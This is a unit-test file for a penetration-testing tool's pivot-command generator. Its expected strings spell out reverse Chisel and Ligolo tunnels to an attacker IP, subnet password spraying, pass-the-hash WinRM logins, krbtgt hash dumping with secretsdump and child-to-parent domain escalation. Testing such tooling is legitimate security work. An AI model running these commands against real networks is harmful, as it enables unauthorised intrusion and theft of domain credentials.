import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import {
  generatePivotCommands,
  copyPivotCommandWithFeedback,
  getPivotTypeLabel,
  getPivotTypeDescription,
  getPivotTypeColor,
  formatProxychainsConf,
  isTunnelEdge,
  isAdTrustEdge,
  isLateralEdge,
} from '../../utils/pivotCommandUtils';
import * as helpers from '../../utils/helpers';
import { AttackGraphEdge, AttackEdgeType } from '../../types';

describe('pivotCommandUtils', () => {
  beforeEach(() => {
    vi.restoreAllMocks();
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  describe('generatePivotCommands for all edge types', () => {
    const baseEdge = (type: AttackEdgeType, extra: Partial<AttackGraphEdge> = {}): AttackGraphEdge => ({
      id: `edge-${type}`,
      sourceId: 'node-src',
      targetId: 'node-tgt',
      type,
      status: 'potential',
      createdAt: '2026-09-26T20:00:00Z',
      ...extra,
    });

    it('generates SSH dynamic forwarding on the default SOCKS port, never the LPORT', () => {
      const result = generatePivotCommands(
        baseEdge('pivot-ssh', { status: 'compromised' }),
        '10.10.10.50',
        '172.16.1.10',
        '10.10.14.15',
        '9001'
      );

      expect(result.listenerCommand).toContain('ssh -N -D 127.0.0.1:1080 root@10.10.10.50');
      expect(result.quickCopyText).toBe('ssh -N -D 127.0.0.1:1080 root@10.10.10.50');
      expect(result.proxychainsSnippet).toContain('socks5 127.0.0.1 1080');
      expect(result.proxychainsSnippet).not.toContain('9001');
      expect(result.verificationCommand).toBe('proxychains4 -q nmap -sT -Pn -n -p 22,80,135,139,445,3389,5985 172.16.1.10');
    });

    it('uses edge.port for the SSH SOCKS port when set', () => {
      const result = generatePivotCommands(
        baseEdge('pivot-ssh', { port: 9999 }),
        '10.10.10.50',
        '172.16.1.10',
        '10.10.14.15',
        '1080'
      );
      expect(result.quickCopyText).toBe('ssh -N -D 127.0.0.1:9999 root@10.10.10.50');
      expect(result.proxychainsSnippet).toContain('socks5 127.0.0.1 9999');
    });

    it('uses options.user as the SSH login', () => {
      const result = generatePivotCommands(baseEdge('pivot-ssh'), '10.10.10.50', '172.16.1.10', '10.10.14.15', '1080', {
        user: 'svc',
      });
      expect(result.quickCopyText).toBe('ssh -N -D 127.0.0.1:1080 svc@10.10.10.50');
    });

    it('generates Chisel on server port 8001 with a fixed SOCKS port, ignoring LPORT', () => {
      const result = generatePivotCommands(
        baseEdge('pivot-chisel'),
        '10.10.10.60',
        '192.168.100.20',
        '10.10.14.22',
        '9053'
      );

      expect(result.listenerCommand).toContain('./chisel server -p 8001 --reverse');
      expect(result.quickCopyText).toBe('./chisel server -p 8001 --reverse');
      expect(result.clientCommand).toContain('./chisel client 10.10.14.22:8001 R:1080:socks');
      expect(result.clientCommand).not.toContain('.\\chisel.exe');
      expect(result.proxychainsSnippet).toContain('socks5 127.0.0.1 1080');
      expect(result.proxychainsSnippet).not.toContain('9053');
      expect(result.verificationCommand).toContain('proxychains4 -q nmap -sT -Pn -n');
      expect(result.verificationCommand).toContain('192.168.100.20');
    });

    it('lets edge.port override the Chisel server port', () => {
      const result = generatePivotCommands(
        baseEdge('pivot-chisel', { port: 8123 }),
        '10.10.10.60',
        '192.168.100.20',
        '10.10.14.22',
        '9053'
      );
      expect(result.quickCopyText).toBe('./chisel server -p 8123 --reverse');
      expect(result.clientCommand).toContain('./chisel client 10.10.14.22:8123 R:1080:socks');
      expect(result.proxychainsSnippet).toContain('socks5 127.0.0.1 1080');
    });

    it('uses chisel.exe when the pivot host is Windows', () => {
      const result = generatePivotCommands(
        baseEdge('pivot-chisel'),
        '10.10.10.60',
        '192.168.100.20',
        '10.10.14.22',
        '9053',
        { pivotOs: 'Windows' }
      );
      expect(result.clientCommand).toContain('.\\chisel.exe client 10.10.14.22:8001 R:1080:socks');
      expect(result.clientCommand).not.toContain('./chisel client');
      // The server always runs on the attacker machine
      expect(result.quickCopyText).toBe('./chisel server -p 8001 --reverse');
    });

    it('generates Ligolo-ng proxy, agent and a /24 route without ip tuntap', () => {
      const result = generatePivotCommands(
        baseEdge('pivot-ligolo', { status: 'compromised' }),
        '10.10.10.70',
        '10.200.1.5',
        '10.10.14.30',
        '4455'
      );

      expect(result.listenerCommand).toContain('sudo ./proxy -selfcert -laddr 0.0.0.0:11601');
      expect(result.quickCopyText).toBe('sudo ./proxy -selfcert -laddr 0.0.0.0:11601');
      expect(result.clientCommand).toContain('./agent -connect 10.10.14.30:11601 -ignore-cert');
      expect(result.clientCommand).not.toContain('agent.exe');

      const route = result.proxychainsSnippet;
      expect(route).toContain('interface_create --name ligolo');
      expect(route).toContain('interface_add_route --name ligolo --route 10.200.1.0/24');
      expect(route).toContain('tunnel_start --tun ligolo');
      expect(route).toContain('listener_add --addr 0.0.0.0:4455 --to 127.0.0.1:4455 --tcp');
      expect(route).not.toContain('ip tuntap');
      expect(route).not.toContain('/32');
      expect(route).not.toContain('socks5 127.0.0.1');

      // Ligolo routes at layer 3, so no proxychains in the check
      expect(result.verificationCommand).toContain('nmap -sT -Pn -n');
      expect(result.verificationCommand).not.toContain('proxychains4');
      expect(result.verificationCommand).toContain('10.200.1.5');
    });

    it('uses agent.exe when the Ligolo pivot host is Windows', () => {
      const result = generatePivotCommands(
        baseEdge('pivot-ligolo'),
        '10.10.10.70',
        '10.200.1.5',
        '10.10.14.30',
        '4455',
        { pivotOs: 'Windows Server 2019' }
      );
      expect(result.clientCommand).toContain('.\\agent.exe -connect 10.10.14.30:11601 -ignore-cert');
      expect(result.clientCommand).not.toContain('./agent');
    });

    it('generates SOCKS5 proxy commands from edge.port and defaults to 1080 without it', () => {
      const withPort = generatePivotCommands(
        baseEdge('pivot-socks5', { port: 1088 }),
        '10.10.10.80',
        '172.20.0.10',
        '10.10.14.5',
        '9053'
      );
      expect(withPort.listenerCommand).toContain(':1088 ');
      expect(withPort.proxychainsSnippet).toContain('socks5 127.0.0.1 1088');
      expect(withPort.quickCopyText).toBe('socks5 127.0.0.1 1088');
      expect(withPort.verificationCommand).toContain('proxychains4 -q nmap -sT -Pn -n');

      const noPort = generatePivotCommands(baseEdge('pivot-socks5'), '10.10.10.80', '172.20.0.10', '10.10.14.5', '9053');
      expect(noPort.quickCopyText).toBe('socks5 127.0.0.1 1080');
      expect(noPort.proxychainsSnippet).not.toContain('9053');
    });

    it('never uses LPORT as a SOCKS port for any non-tunnel edge', () => {
      const types: AttackEdgeType[] = [
        'ad-trust-bidirectional',
        'ad-trust-parent-child',
        'lateral-cred-reuse',
        'lateral-pth-winrm',
        'domain-admin-path',
        'custom-unknown' as AttackEdgeType,
      ];
      types.forEach((type) => {
        const result = generatePivotCommands(baseEdge(type, { port: 7777 }), '10.10.10.1', '10.10.10.2', '10.10.14.5', '9053');
        expect(result.proxychainsSnippet).toContain('socks5 127.0.0.1 1080');
        expect(result.proxychainsSnippet).toContain('proxychains4 -q');
        expect(result.proxychainsSnippet).not.toContain('9053');
        expect(result.proxychainsSnippet).not.toContain('7777');
      });
    });

    it('generates AD bidirectional trust enumeration commands using the source IP as DNS', () => {
      const result = generatePivotCommands(
        baseEdge('ad-trust-bidirectional'),
        '10.10.10.1',
        '10.10.10.2',
        '10.10.14.5',
        '1080',
        { domain: 'apex.local' }
      );

      expect(result.listenerCommand).toContain('nltest /domain_trusts /all_trusts');
      expect(result.quickCopyText).toBe('nltest /domain_trusts /all_trusts');
      expect(result.clientCommand).toContain('bloodhound-python');
      expect(result.clientCommand).toContain('-d apex.local');
      expect(result.clientCommand).toContain('-ns 10.10.10.1');
      expect(result.clientCommand).not.toContain('-dc ');
      expect(result.verificationCommand).toContain('nxc ldap 10.10.10.2');
    });

    it('generates parent-child trust escalation with impacket-raiseChild on the child domain', () => {
      const result = generatePivotCommands(
        baseEdge('ad-trust-parent-child'),
        '10.10.10.10',
        '10.10.10.20',
        '10.10.14.5',
        '1080',
        { domain: 'sec.corp', sourceDomain: 'child.sec.corp', user: 'Administrator', password: 'Pw1!' }
      );

      expect(result.quickCopyText).toBe("impacket-raiseChild child.sec.corp/Administrator:'Pw1!' -target-exec 10.10.10.20");
      expect(result.listenerCommand).toContain('impacket-raiseChild');
      expect(result.listenerCommand).toContain('child.sec.corp');
      expect(result.clientCommand).toContain('impacket-lookupsid');
      expect(result.verificationCommand).toContain('nxc smb 10.10.10.20');

      const all = Object.values(result).join('\n');
      expect(all).not.toContain('S-1-5-21-CHILD');
      expect(all).not.toMatch(/\bHASH\b/);
      expect(all).not.toContain('mimikatz #');
    });

    it('falls back to the domain when no source domain is given for parent-child trust', () => {
      const result = generatePivotCommands(
        baseEdge('ad-trust-parent-child'),
        '10.10.10.10',
        '10.10.10.20',
        '10.10.14.5',
        '1080',
        { domain: 'sec.corp' }
      );
      expect(result.quickCopyText).toContain('impacket-raiseChild sec.corp/Administrator:');
    });

    it('uses the -hashes :<hash> form for parent-child trust when a hash is given', () => {
      const result = generatePivotCommands(
        baseEdge('ad-trust-parent-child'),
        '10.10.10.10',
        '10.10.10.20',
        '10.10.14.5',
        '1080',
        { domain: 'sec.corp', sourceDomain: 'child.sec.corp', user: 'krbtgt', hash: 'e52cac67419a9a22ecb08dc5bf8fec60' }
      );
      expect(result.quickCopyText).toBe(
        'impacket-raiseChild -hashes :e52cac67419a9a22ecb08dc5bf8fec60 child.sec.corp/krbtgt -target-exec 10.10.10.20'
      );
      expect(result.clientCommand).toContain('-hashes :e52cac67419a9a22ecb08dc5bf8fec60 child.sec.corp/krbtgt@10.10.10.10');
    });

    it('generates credential reuse that sprays the /24 with a password', () => {
      const result = generatePivotCommands(
        baseEdge('lateral-cred-reuse', { status: 'compromised' }),
        '10.10.10.15',
        '10.10.10.16',
        '10.10.14.5',
        '1080',
        { user: 'svc_backup', password: 'SuperSecret123!' }
      );

      expect(result.quickCopyText).toBe("nxc smb 10.10.10.0/24 -u 'svc_backup' -p 'SuperSecret123!' --continue-on-success");
      expect(result.listenerCommand).toContain(result.quickCopyText);
      expect(result.clientCommand).toContain("nxc smb 10.10.10.16 -u 'svc_backup' -p 'SuperSecret123!' --shares");
      expect(result.verificationCommand).toContain('-x whoami');
      expect(result.verificationCommand).toContain('10.10.10.16');
      expect(result.proxychainsSnippet).toContain('socks5 127.0.0.1 1080');
    });

    it('uses -H for credential reuse when a hash is given', () => {
      const hash = 'e52cac67419a9a22ecb08dc5bf8fec60';
      const result = generatePivotCommands(
        baseEdge('lateral-cred-reuse'),
        '10.10.10.15',
        '10.10.10.16',
        '10.10.14.5',
        '1080',
        { user: 'svc_backup', password: 'ignored', hash }
      );
      expect(result.quickCopyText).toBe(`nxc smb 10.10.10.0/24 -u 'svc_backup' -H ${hash} --continue-on-success`);
      expect(result.quickCopyText).not.toContain('-p ');
      expect(result.clientCommand).toContain(`-H ${hash}`);
    });

    it('generates pass-the-hash WinRM commands with -H and distinct step texts', () => {
      const hash = 'e52cac67419a9a22ecb08dc5bf8fec60';
      const result = generatePivotCommands(
        baseEdge('lateral-pth-winrm', { status: 'compromised' }),
        '10.10.10.33',
        '10.10.10.44',
        '10.10.14.5',
        '1080',
        { user: 'Administrator', hash }
      );

      expect(result.quickCopyText).toBe(`evil-winrm -i 10.10.10.44 -u 'Administrator' -H ${hash}`);
      expect(result.clientCommand).toContain(result.quickCopyText);
      expect(result.listenerCommand).toContain('nxc winrm 10.10.10.44');
      expect(result.listenerCommand).toContain(`-H ${hash}`);
      expect(result.verificationCommand).toContain('whoami /groups');

      const steps = [result.listenerCommand, result.clientCommand, result.verificationCommand];
      expect(new Set(steps).size).toBe(steps.length);
    });

    it('uses the password for pass-the-hash WinRM when no hash is given', () => {
      const result = generatePivotCommands(
        baseEdge('lateral-pth-winrm'),
        '10.10.10.33',
        '10.10.10.44',
        '10.10.14.5',
        '1080',
        { user: 'Administrator', password: 'Pw1!' }
      );
      expect(result.quickCopyText).toBe("evil-winrm -i 10.10.10.44 -u 'Administrator' -p 'Pw1!'");
      expect(result.quickCopyText).not.toContain('-H ');
    });

    it('generates domain admin path with impacket-secretsdump and bloodhound -ns', () => {
      const result = generatePivotCommands(
        baseEdge('domain-admin-path', { status: 'compromised' }),
        '10.10.10.88',
        '10.10.10.99',
        '10.10.14.5',
        '1080',
        { domain: 'inlanefreight.htb', user: 'Administrator', password: 'Password123!' }
      );

      expect(result.quickCopyText).toBe(
        "impacket-secretsdump 'inlanefreight.htb/Administrator:Password123!'@10.10.10.99 -just-dc-user krbtgt"
      );
      expect(result.listenerCommand).toContain(result.quickCopyText);
      expect(result.clientCommand).toContain('bloodhound-python');
      expect(result.clientCommand).toContain('-ns 10.10.10.99');
      expect(result.clientCommand).not.toContain('-dc ');
      expect(result.verificationCommand).toBe(
        "impacket-secretsdump 'inlanefreight.htb/Administrator:Password123!'@10.10.10.99 -just-dc-ntlm"
      );
      const all = Object.values(result).join('\n');
      expect(all).not.toContain('secretsdump.py');
    });

    it('uses -hashes :<hash> for domain admin path when a hash is given', () => {
      const hash = 'e52cac67419a9a22ecb08dc5bf8fec60';
      const result = generatePivotCommands(
        baseEdge('domain-admin-path'),
        '10.10.10.88',
        '10.10.10.99',
        '10.10.14.5',
        '1080',
        { domain: 'inlanefreight.htb', user: 'Administrator', hash }
      );
      expect(result.quickCopyText).toBe(
        `impacket-secretsdump -hashes :${hash} 'inlanefreight.htb/Administrator'@10.10.10.99 -just-dc-user krbtgt`
      );
      expect(result.verificationCommand).toContain(`-hashes :${hash}`);
    });

    it('handles empty or missing parameters gracefully with robust fallbacks', () => {
      const result = generatePivotCommands(baseEdge('pivot-ssh', { sourceId: 'src-id', targetId: 'tgt-id' }), '', '', '', '');
      expect(result.quickCopyText).toBe('ssh -N -D 127.0.0.1:1080 root@src-id');
      expect(result.proxychainsSnippet).toContain('socks5 127.0.0.1 1080');
      expect(result.verificationCommand).toContain('tgt-id');

      const chisel = generatePivotCommands(baseEdge('pivot-chisel'), '', '', '', '');
      expect(chisel.clientCommand).toContain('./chisel client 10.10.14.X:8001 R:1080:socks');
    });
  });

  describe('copyPivotCommandWithFeedback', () => {
    it('invokes safeCopyToClipboard and playCyberSound when soundEnabled is true', async () => {
      const copySpy = vi.spyOn(helpers, 'safeCopyToClipboard').mockResolvedValue(true);
      const soundSpy = vi.spyOn(helpers, 'playCyberSound').mockImplementation(() => {});

      const ok = await copyPivotCommandWithFeedback('ssh -N -D 1080 root@10.10.10.1', true);
      expect(ok).toBe(true);
      expect(copySpy).toHaveBeenCalledWith('ssh -N -D 1080 root@10.10.10.1');
      expect(soundSpy).toHaveBeenCalledWith('copy');
    });

    it('does not play sound when soundEnabled is false', async () => {
      const copySpy = vi.spyOn(helpers, 'safeCopyToClipboard').mockResolvedValue(true);
      const soundSpy = vi.spyOn(helpers, 'playCyberSound').mockImplementation(() => {});

      const ok = await copyPivotCommandWithFeedback('chisel server -p 8000', false);
      expect(ok).toBe(true);
      expect(copySpy).toHaveBeenCalledWith('chisel server -p 8000');
      expect(soundSpy).not.toHaveBeenCalled();
    });

    it('handles clipboard failure gracefully without playing sound', async () => {
      vi.spyOn(helpers, 'safeCopyToClipboard').mockResolvedValue(false);
      const soundSpy = vi.spyOn(helpers, 'playCyberSound').mockImplementation(() => {});

      const ok = await copyPivotCommandWithFeedback('test', true);
      expect(ok).toBe(false);
      expect(soundSpy).not.toHaveBeenCalled();
    });
  });

  describe('classification and formatting helpers', () => {
    it('returns correct metadata labels and descriptions', () => {
      expect(getPivotTypeLabel('pivot-ssh')).toBe('SSH Dynamic Tunnel');
      expect(getPivotTypeLabel('pivot-chisel')).toBe('Chisel Reverse SOCKS');
      expect(getPivotTypeDescription('pivot-ligolo')).toContain('Layer 3 TUN');
      expect(getPivotTypeColor('domain-admin-path')).toBe('#EF4444');
    });

    it('formats proxychains configuration correctly', () => {
      expect(formatProxychainsConf(1080)).toBe('[ProxyList]\nsocks5 127.0.0.1 1080');
      expect(formatProxychainsConf('9053')).toBe('[ProxyList]\nsocks5 127.0.0.1 9053');
    });

    it('correctly classifies edge categories', () => {
      const tunnelTypes: AttackEdgeType[] = ['pivot-ssh', 'pivot-chisel', 'pivot-ligolo', 'pivot-socks5'];
      tunnelTypes.forEach((t) => {
        expect(isTunnelEdge(t)).toBe(true);
        expect(isAdTrustEdge(t)).toBe(false);
        expect(isLateralEdge(t)).toBe(false);
      });

      const adTypes: AttackEdgeType[] = ['ad-trust-bidirectional', 'ad-trust-parent-child'];
      adTypes.forEach((t) => {
        expect(isAdTrustEdge(t)).toBe(true);
        expect(isTunnelEdge(t)).toBe(false);
      });

      const lateralTypes: AttackEdgeType[] = ['lateral-cred-reuse', 'lateral-pth-winrm', 'domain-admin-path'];
      lateralTypes.forEach((t) => {
        expect(isLateralEdge(t)).toBe(true);
        expect(isTunnelEdge(t)).toBe(false);
      });
    });
  });
});
